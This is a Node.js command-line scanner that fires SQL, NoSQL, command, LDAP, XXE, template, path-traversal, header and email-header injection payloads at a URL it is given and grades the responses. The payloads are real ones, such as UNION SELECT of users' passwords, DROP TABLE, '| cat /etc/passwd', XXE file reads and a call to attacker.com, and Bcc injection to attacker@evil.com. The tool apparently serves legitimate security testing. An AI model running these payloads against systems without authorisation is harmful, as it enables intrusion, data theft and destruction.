#!/usr/bin/env node

/**
 * Input Sanitization & Injection Test
 * Comprehensive test for input validation and sanitization vulnerabilities
 * 
 * Tests include:
 * 1. SQL Injection in various parameters
 * 2. NoSQL Injection attempts
 * 3. Command Injection
 * 4. LDAP Injection
 * 5. XML/XXE Injection
 * 6. Template Injection (SSTI)
 * 7. Path Traversal
 * 8. Header Injection
 * 9. Email Header Injection
 * 10. Unicode/Encoding attacks
 */

const https = require('https');
const http = require('http');
const { URL } = require('url');
const fs = require('fs');
const path = require('path');

class InputSanitizationTester {
    constructor(targetUrl) {
        this.targetUrl = targetUrl;
        this.results = {
            timestamp: new Date().toISOString(),
            target: targetUrl,
            testType: 'Input Sanitization & Injection Test',
            tests: [],
            summary: { total: 0, passed: 0, failed: 0, warnings: 0, critical: 0 },
            grade: '',
            score: 0,
            vulnerabilities: []
        };
    }

    async runAllTests() {
        console.log('\n╔══════════════════════════════════════════════════════════════════════════╗');
        console.log('║         💉 INPUT SANITIZATION & INJECTION TEST SUITE 💉                 ║');
        console.log('╚══════════════════════════════════════════════════════════════════════════╝\n');
        console.log(`🎯 Target: ${this.targetUrl}\n`);

        await this.testSQLInjection();
        await this.testNoSQLInjection();
        await this.testCommandInjection();
        await this.testLDAPInjection();
        await this.testXXEInjection();
        await this.testTemplateInjection();
        await this.testPathTraversal();
        await this.testHeaderInjection();
        await this.testEmailHeaderInjection();
        await this.testUnicodeAttacks();
        await this.testNullByteInjection();
        await this.testOverflowInputs();

        this.calculateScore();
        this.generateReports();
        
        return this.results;
    }

    async makeRequest(url, options = {}) {
        return new Promise((resolve, reject) => {
            const urlObj = new URL(url);
            const protocol = urlObj.protocol === 'https:' ? https : http;
            
            const requestOptions = {
                method: options.method || 'GET',
                headers: {
                    'User-Agent': 'InputSanitizationTester/1.0',
                    ...options.headers
                },
                hostname: urlObj.hostname,
                port: urlObj.port || (urlObj.protocol === 'https:' ? 443 : 80),
                path: urlObj.pathname + urlObj.search,
                timeout: 30000, // Increased to 30 seconds
                rejectUnauthorized: false
            };

            const req = protocol.request(requestOptions, (res) => {
                let data = '';
                res.on('data', chunk => data += chunk);
                res.on('end', () => resolve({
                    statusCode: res.statusCode,
                    headers: res.headers,
                    body: data
                }));
            });

            req.on('error', (error) => {
                resolve({ 
                    statusCode: 0,
                    headers: {},
                    body: '',
                    error: error.message,
                    skipped: true
                });
            });
            
            req.on('timeout', () => {
                req.destroy();
                resolve({ 
                    statusCode: 0,
                    headers: {},
                    body: '',
                    error: 'Request timeout',
                    skipped: true
                });
            });

            if (options.body) req.write(options.body);
            req.end();
        });
    }

    // Test 1: SQL Injection
    async testSQLInjection() {
        console.log('🔍 Test 1: SQL Injection Detection');
        
        const sqlPayloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "1; DROP TABLE users--",
            "1' AND '1'='1",
            "admin'--",
            "' UNION SELECT NULL--",
            "' UNION SELECT username, password FROM users--",
            "1 AND 1=1",
            "1 AND 1=2",
            "'; WAITFOR DELAY '0:0:5'--",
            "1; SELECT SLEEP(5)--"
        ];

        const sqlErrorPatterns = [
            /sql syntax/i,
            /mysql_/i,
            /mysqli_/i,
            /ORA-\d+/i,
            /PostgreSQL/i,
            /SQLite/i,
            /ODBC/i,
            /SQL Server/i,
            /syntax error/i,
            /unclosed quotation/i,
            /unterminated string/i
        ];

        let vulnerableCount = 0;

        for (const payload of sqlPayloads.slice(0, 5)) {
            try {
                const testUrl = `${this.targetUrl}?id=${encodeURIComponent(payload)}&q=${encodeURIComponent(payload)}`;
                const response = await this.makeRequest(testUrl);
                
                // Check for SQL errors in response
                for (const pattern of sqlErrorPatterns) {
                    if (pattern.test(response.body)) {
                        vulnerableCount++;
                        this.results.vulnerabilities.push({
                            type: 'SQL Injection',
                            severity: 'CRITICAL',
                            payload: payload,
                            evidence: `SQL error pattern matched: ${pattern}`
                        });
                        break;
                    }
                }

                // Check for time-based SQLi (response time)
                const start = Date.now();
                const timePayload = "1'; SELECT SLEEP(3)--";
                await this.makeRequest(`${this.targetUrl}?id=${encodeURIComponent(timePayload)}`);
                const elapsed = Date.now() - start;
                
                if (elapsed > 3000) {
                    vulnerableCount++;
                }
            } catch (e) {
                // Continue testing
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('SQL Injection', 'CRITICAL',
                `${vulnerableCount} potential SQL injection vulnerabilities detected!`, 'critical');
        } else {
            this.addResult('SQL Injection', 'PASS',
                'No SQL injection vulnerabilities detected in tested parameters', 'low');
        }
    }

    // Test 2: NoSQL Injection
    async testNoSQLInjection() {
        console.log('🔍 Test 2: NoSQL Injection Detection');
        
        const nosqlPayloads = [
            '{"$gt": ""}',
            '{"$ne": null}',
            '{"$where": "1==1"}',
            '{"$regex": ".*"}',
            '[$ne]=1',
            '{"username": {"$gt": ""}, "password": {"$gt": ""}}',
            '{"$or": [{"a": 1}, {"b": 2}]}'
        ];

        let vulnerableCount = 0;

        for (const payload of nosqlPayloads.slice(0, 3)) {
            try {
                // Test in query string
                const testUrl = `${this.targetUrl}?filter=${encodeURIComponent(payload)}`;
                const response = await this.makeRequest(testUrl);
                
                // Test in POST body
                const postResponse = await this.makeRequest(this.targetUrl, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: payload
                }).catch(() => null);

                // Check for MongoDB errors
                if (response.body.includes('MongoError') || 
                    response.body.includes('$where') ||
                    (postResponse && postResponse.body.includes('MongoError'))) {
                    vulnerableCount++;
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('NoSQL Injection', 'CRITICAL',
                `${vulnerableCount} potential NoSQL injection vulnerabilities detected!`, 'critical');
        } else {
            this.addResult('NoSQL Injection', 'PASS',
                'No NoSQL injection vulnerabilities detected', 'low');
        }
    }

    // Test 3: Command Injection
    async testCommandInjection() {
        console.log('🔍 Test 3: Command Injection Detection');
        
        const cmdPayloads = [
            '; ls -la',
            '| cat /etc/passwd',
            '`id`',
            '$(whoami)',
            '; ping -c 1 127.0.0.1',
            '| dir',
            '& dir',
            '|| dir',
            '; echo vulnerable',
            '| echo vulnerable'
        ];

        const cmdIndicators = [
            /root:/i,
            /bin\/bash/i,
            /uid=/i,
            /gid=/i,
            /Directory of/i,
            /Volume Serial/i,
            /vulnerable/i
        ];

        let vulnerableCount = 0;

        for (const payload of cmdPayloads.slice(0, 4)) {
            try {
                const testUrl = `${this.targetUrl}?cmd=${encodeURIComponent(payload)}&file=${encodeURIComponent(payload)}`;
                const response = await this.makeRequest(testUrl);
                
                for (const pattern of cmdIndicators) {
                    if (pattern.test(response.body)) {
                        vulnerableCount++;
                        this.results.vulnerabilities.push({
                            type: 'Command Injection',
                            severity: 'CRITICAL',
                            payload: payload,
                            evidence: 'System command output detected in response'
                        });
                        break;
                    }
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('Command Injection', 'CRITICAL',
                `${vulnerableCount} potential command injection vulnerabilities!`, 'critical');
        } else {
            this.addResult('Command Injection', 'PASS',
                'No command injection vulnerabilities detected', 'low');
        }
    }

    // Test 4: LDAP Injection
    async testLDAPInjection() {
        console.log('🔍 Test 4: LDAP Injection Detection');
        
        const ldapPayloads = [
            '*',
            '*)(uid=*))(|(uid=*',
            '*)(&',
            '*))%00',
            'admin)(&)',
            '*))(|(password=*'
        ];

        let vulnerableCount = 0;

        for (const payload of ldapPayloads.slice(0, 3)) {
            try {
                const testUrl = `${this.targetUrl}?user=${encodeURIComponent(payload)}`;
                const response = await this.makeRequest(testUrl);
                
                // Check for LDAP errors or unexpected data
                if (response.body.includes('LDAP') || 
                    response.body.includes('ldap_') ||
                    response.body.includes('Invalid DN')) {
                    vulnerableCount++;
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('LDAP Injection', 'CRITICAL',
                `${vulnerableCount} potential LDAP injection points detected!`, 'critical');
        } else {
            this.addResult('LDAP Injection', 'PASS',
                'No LDAP injection vulnerabilities detected', 'low');
        }
    }

    // Test 5: XXE Injection
    async testXXEInjection() {
        console.log('🔍 Test 5: XML External Entity (XXE) Injection');
        
        const xxePayloads = [
            `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
            `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>`,
            `<?xml version="1.0"?><!DOCTYPE data [<!ENTITY file SYSTEM "expect://id">]><data>&file;</data>`,
            `<?xml version="1.0"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM "http://attacker.com/xxe">]><foo>&xxe;</foo>`
        ];

        let vulnerableCount = 0;

        for (const payload of xxePayloads.slice(0, 2)) {
            try {
                const response = await this.makeRequest(this.targetUrl, {
                    method: 'POST',
                    headers: { 
                        'Content-Type': 'application/xml',
                        'Content-Type': 'text/xml'
                    },
                    body: payload
                });

                // Check for file contents or errors indicating XXE
                if (response.body.includes('root:') || 
                    response.body.includes('[extensions]') ||
                    response.body.includes('uid=')) {
                    vulnerableCount++;
                    this.results.vulnerabilities.push({
                        type: 'XXE Injection',
                        severity: 'CRITICAL',
                        payload: 'XXE payload',
                        evidence: 'System file contents returned'
                    });
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('XXE Injection', 'CRITICAL',
                `XXE vulnerability confirmed!`, 'critical');
        } else {
            this.addResult('XXE Injection', 'PASS',
                'No XXE vulnerabilities detected', 'low');
        }
    }

    // Test 6: Server-Side Template Injection (SSTI)
    async testTemplateInjection() {
        console.log('🔍 Test 6: Server-Side Template Injection (SSTI)');
        
        const sstiPayloads = [
            '{{7*7}}',                          // Jinja2, Twig
            '${7*7}',                           // FreeMarker, Velocity
            '<%= 7*7 %>',                       // ERB
            '#{7*7}',                           // Ruby
            '*{7*7}',                           // Thymeleaf
            '{{constructor.constructor("return 7*7")()}}', // JavaScript
            '{{config}}',                       // Jinja2 - config leak
            '${T(java.lang.Runtime).getRuntime()}' // Spring Expression
        ];

        let vulnerableCount = 0;

        for (const payload of sstiPayloads) {
            try {
                const testUrl = `${this.targetUrl}?name=${encodeURIComponent(payload)}&template=${encodeURIComponent(payload)}`;
                const response = await this.makeRequest(testUrl);
                
                // Check if template was evaluated
                if (response.body.includes('49') && !response.body.includes(payload)) {
                    vulnerableCount++;
                    this.results.vulnerabilities.push({
                        type: 'SSTI',
                        severity: 'CRITICAL',
                        payload: payload,
                        evidence: 'Template expression evaluated (7*7=49)'
                    });
                }
                
                // Check for config leaks
                if (response.body.includes('SECRET_KEY') || 
                    response.body.includes('DATABASE_')) {
                    vulnerableCount++;
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('Template Injection', 'CRITICAL',
                `${vulnerableCount} SSTI vulnerabilities detected!`, 'critical');
        } else {
            this.addResult('Template Injection', 'PASS',
                'No template injection vulnerabilities detected', 'low');
        }
    }

    // Test 7: Path Traversal
    async testPathTraversal() {
        console.log('🔍 Test 7: Path Traversal Detection');
        
        const pathPayloads = [
            '../../../etc/passwd',
            '..\\..\\..\\windows\\win.ini',
            '....//....//....//etc/passwd',
            '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
            '..%252f..%252f..%252fetc/passwd',
            '/etc/passwd%00.jpg',
            '....\\....\\....\\windows\\win.ini'
        ];

        const pathIndicators = [
            /root:/,
            /\[extensions\]/,
            /\[fonts\]/,
            /bin\/bash/,
            /sbin\/nologin/
        ];

        let vulnerableCount = 0;

        for (const payload of pathPayloads) {
            try {
                const testUrl = `${this.targetUrl}?file=${encodeURIComponent(payload)}&path=${encodeURIComponent(payload)}`;
                const response = await this.makeRequest(testUrl);
                
                for (const pattern of pathIndicators) {
                    if (pattern.test(response.body)) {
                        vulnerableCount++;
                        this.results.vulnerabilities.push({
                            type: 'Path Traversal',
                            severity: 'CRITICAL',
                            payload: payload,
                            evidence: 'System file contents accessed'
                        });
                        break;
                    }
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('Path Traversal', 'CRITICAL',
                `${vulnerableCount} path traversal vulnerabilities detected!`, 'critical');
        } else {
            this.addResult('Path Traversal', 'PASS',
                'No path traversal vulnerabilities detected', 'low');
        }
    }

    // Test 8: Header Injection
    async testHeaderInjection() {
        console.log('🔍 Test 8: HTTP Header Injection');
        
        const headerPayloads = [
            'test\r\nX-Injected: true',
            'test%0d%0aX-Injected:%20true',
            'test\r\nSet-Cookie: malicious=true',
            'test%0d%0aLocation:%20http://evil.com'
        ];

        let vulnerableCount = 0;

        for (const payload of headerPayloads) {
            try {
                const testUrl = `${this.targetUrl}?redirect=${encodeURIComponent(payload)}`;
                const response = await this.makeRequest(testUrl);
                
                // Check for injected headers
                if (response.headers['x-injected'] || 
                    response.headers['set-cookie']?.includes('malicious')) {
                    vulnerableCount++;
                    this.results.vulnerabilities.push({
                        type: 'Header Injection',
                        severity: 'HIGH',
                        payload: payload,
                        evidence: 'Injected header appeared in response'
                    });
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('Header Injection', 'FAIL',
                `${vulnerableCount} header injection vulnerabilities detected!`, 'high');
        } else {
            this.addResult('Header Injection', 'PASS',
                'No header injection vulnerabilities detected', 'low');
        }
    }

    // Test 9: Email Header Injection
    async testEmailHeaderInjection() {
        console.log('🔍 Test 9: Email Header Injection');
        
        const emailPayloads = [
            'test@example.com%0ABcc: attacker@evil.com',
            'test@example.com\r\nBcc: attacker@evil.com',
            'test@example.com%0d%0aBcc:%20attacker@evil.com',
            'test@example.com\nContent-Type: text/html'
        ];

        try {
            // Try common contact/email endpoints
            const endpoints = ['/contact', '/api/contact', '/email', '/send-email', '/feedback'];
            let vulnerableCount = 0;

            for (const endpoint of endpoints) {
                for (const payload of emailPayloads.slice(0, 2)) {
                    try {
                        const response = await this.makeRequest(
                            new URL(endpoint, this.targetUrl).href,
                            {
                                method: 'POST',
                                headers: { 'Content-Type': 'application/json' },
                                body: JSON.stringify({
                                    email: payload,
                                    from: payload,
                                    to: payload
                                })
                            }
                        );

                        // Check for successful injection indicators
                        if (response.statusCode === 200 && 
                            !response.body.includes('invalid') &&
                            !response.body.includes('error')) {
                            vulnerableCount++;
                        }
                    } catch (e) {
                        // Continue
                    }
                }
            }

            if (vulnerableCount > 0) {
                this.addResult('Email Header Injection', 'WARNING',
                    'Potential email header injection - manual verification needed', 'medium');
            } else {
                this.addResult('Email Header Injection', 'PASS',
                    'No email header injection vulnerabilities detected', 'low');
            }
        } catch (error) {
            this.addResult('Email Header Injection', 'INFO',
                'Email endpoints not accessible for testing', 'low');
        }
    }

    // Test 10: Unicode/Encoding Attacks
    async testUnicodeAttacks() {
        console.log('🔍 Test 10: Unicode & Encoding Attacks');
        
        const unicodePayloads = [
            '\u202e\u0041\u0042\u0043',  // Right-to-left override
            '%00',                        // Null byte
            '%ff',                        // High byte
            '\uff1c\uff1e',               // Full-width < >
            '＜script＞',                 // Full-width XSS attempt
            '\u003c\u0073\u0063\u0072\u0069\u0070\u0074\u003e', // Unicode <script>
            '%u003c%u0073%u0063%u0072%u0069%u0070%u0074%u003e'  // IIS Unicode
        ];

        let vulnerableCount = 0;

        for (const payload of unicodePayloads) {
            try {
                const testUrl = `${this.targetUrl}?q=${encodeURIComponent(payload)}`;
                const response = await this.makeRequest(testUrl);
                
                // Check if payload was reflected without proper encoding
                if (response.body.includes('<script>') || 
                    response.body.includes('&#x') ||
                    response.body.includes('\u0000')) {
                    vulnerableCount++;
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('Unicode Attacks', 'WARNING',
                `${vulnerableCount} potential unicode bypass vulnerabilities`, 'medium');
        } else {
            this.addResult('Unicode Attacks', 'PASS',
                'Unicode/encoding attacks properly handled', 'low');
        }
    }

    // Test 11: Null Byte Injection
    async testNullByteInjection() {
        console.log('🔍 Test 11: Null Byte Injection');
        
        const nullPayloads = [
            'file.txt%00.jpg',
            'file.php%00.jpg',
            '../../../etc/passwd%00.png',
            'test\x00admin'
        ];

        let vulnerableCount = 0;

        for (const payload of nullPayloads) {
            try {
                const testUrl = `${this.targetUrl}?file=${encodeURIComponent(payload)}`;
                const response = await this.makeRequest(testUrl);
                
                // Check for null byte bypass indicators
                if (response.body.includes('root:') || 
                    response.statusCode === 200 && response.body.length > 1000) {
                    vulnerableCount++;
                }
            } catch (e) {
                // Continue
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('Null Byte Injection', 'WARNING',
                `${vulnerableCount} potential null byte vulnerabilities`, 'high');
        } else {
            this.addResult('Null Byte Injection', 'PASS',
                'No null byte injection vulnerabilities detected', 'low');
        }
    }

    // Test 12: Buffer Overflow / Input Overflow
    async testOverflowInputs() {
        console.log('🔍 Test 12: Input Overflow Testing');
        
        const overflowPayloads = [
            'A'.repeat(1000),
            'A'.repeat(10000),
            '%s'.repeat(100),
            '%n'.repeat(100),
            '${}'.repeat(100)
        ];

        let vulnerableCount = 0;

        for (const payload of overflowPayloads) {
            try {
                const testUrl = `${this.targetUrl}?q=${encodeURIComponent(payload.substring(0, 5000))}`;
                const response = await this.makeRequest(testUrl);
                
                // Check for server errors or unusual behavior
                if (response.statusCode === 500 || 
                    response.body.includes('stack trace') ||
                    response.body.includes('memory')) {
                    vulnerableCount++;
                }
            } catch (e) {
                if (e.message.includes('timeout')) {
                    vulnerableCount++;
                }
            }
        }

        if (vulnerableCount > 0) {
            this.addResult('Input Overflow', 'WARNING',
                `Server may be vulnerable to overflow attacks (${vulnerableCount} issues)`, 'high');
        } else {
            this.addResult('Input Overflow', 'PASS',
                'Server handles large inputs properly', 'low');
        }
    }

    addResult(testName, status, message, severity, details = '') {
        this.results.tests.push({
            test: testName,
            status,
            message,
            severity,
            details,
            timestamp: new Date().toISOString()
        });
        
        this.results.summary.total++;
        
        switch (status) {
            case 'PASS': this.results.summary.passed++; break;
            case 'FAIL':
            case 'CRITICAL':
                this.results.summary.failed++;
                if (status === 'CRITICAL') this.results.summary.critical++;
                break;
            case 'WARNING': this.results.summary.warnings++; break;
        }

        const icons = {
            'PASS': '✅', 'FAIL': '❌', 'CRITICAL': '🚨',
            'WARNING': '⚠️', 'INFO': 'ℹ️', 'ERROR': '💥'
        };
        
        console.log(`   ${icons[status] || '•'} ${testName}: ${message}`);
        if (details) console.log(`      └─ ${details}`);
        console.log('');
    }

    calculateScore() {
        const { passed, failed, warnings, total, critical } = this.results.summary;
        
        let score = 100;
        score -= critical * 30;
        score -= (failed - critical) * 15;
        score -= warnings * 5;
        
        this.results.score = Math.max(0, Math.min(100, Math.round(score)));

        if (critical > 0) this.results.grade = 'F';
        else if (this.results.score >= 90) this.results.grade = 'A';
        else if (this.results.score >= 80) this.results.grade = 'B';
        else if (this.results.score >= 70) this.results.grade = 'C';
        else if (this.results.score >= 60) this.results.grade = 'D';
        else this.results.grade = 'F';

        console.log('\n' + '═'.repeat(75));
        console.log('                   INPUT SANITIZATION TEST SUMMARY                        ');
        console.log('═'.repeat(75) + '\n');
        console.log(`   📊 Score: ${this.results.score}/100 | 🏆 Grade: ${this.results.grade}`);
        console.log(`   ✅ Passed: ${passed} | ❌ Failed: ${failed} (${critical} critical) | ⚠️ Warnings: ${warnings}\n`);
    }

    generateReports() {
        const timestamp = new Date().toISOString().replace(/[:.]/g, '-');
        const reportsDir = path.join(__dirname, '../../reports/comprehensive-scan');
        
        if (!fs.existsSync(reportsDir)) {
            fs.mkdirSync(reportsDir, { recursive: true });
        }

        const jsonPath = path.join(reportsDir, `input-sanitization-${timestamp}.json`);
        fs.writeFileSync(jsonPath, JSON.stringify(this.results, null, 2));
        console.log(`   📄 Report: ${jsonPath}\n`);
    }
}

if (require.main === module) {
    const targetUrl = process.argv[2];
    if (!targetUrl) {
        console.error('Usage: node input-sanitization-test.js <target-url>');
        process.exit(1);
    }
    new InputSanitizationTester(targetUrl).runAllTests().catch(console.error);
}

module.exports = InputSanitizationTester;

